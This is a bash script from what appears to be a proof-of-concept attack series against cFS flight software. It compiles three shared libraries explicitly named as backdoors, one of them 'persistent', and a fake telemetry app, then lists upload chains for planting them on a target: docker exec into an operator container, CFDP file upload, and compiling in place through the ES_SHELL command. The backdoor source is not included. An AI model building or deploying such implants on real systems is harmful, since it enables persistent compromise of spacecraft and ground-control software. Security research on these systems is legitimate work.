#!/bin/bash
# build_backdoors.sh — Build backdoor .so files for POC-28
# Run INSIDE cFS container or cross-compile environment

CFS_INCLUDE=/home/user/cFS/build/native/default_cpu1/inc
# If cross-compiling, set:
# CROSS_CC=arm-linux-gnueabihf-gcc
CROSS_CC=${CROSS_CC:-gcc}

echo "[*] Building bd_simple.so..."
$CROSS_CC -shared -fPIC \
    -I$CFS_INCLUDE \
    bd_simple.c \
    -o bd_simple.so 2>&1 && echo "[+] bd_simple.so OK"

echo "[*] Building bd_persistent.so..."
$CROSS_CC -shared -fPIC \
    -I$CFS_INCLUDE \
    bd_persistent.c \
    -o bd_persistent.so 2>&1 && echo "[+] bd_persistent.so OK"

echo "[*] Building fake_to_lab.so..."
$CROSS_CC -shared -fPIC \
    -I$CFS_INCLUDE \
    fake_to_lab.c \
    -o fake_to_lab.so 2>&1 && echo "[+] fake_to_lab.so OK"

echo ""
echo "Upload chain:"
echo "  Option A — Build inside container:"
echo "    docker cp bd_simple.c openc3-operator:/cf/"
echo "    docker exec openc3-operator gcc -shared -fPIC /cf/bd_simple.c -o /cf/bd_simple.so"
echo ""
echo "  Option B — CFDP upload (POC-30):"
echo "    python3 poc_30_cfdp_backdoor.py --upload bd_simple.so --dest /cf/"
echo ""
echo "  Option C — ES_SHELL compile-in-place:"
echo "    ES_SHELL: 'cd /cf && gcc -shared -fPIC bd_simple.c -o bd_simple.so'"
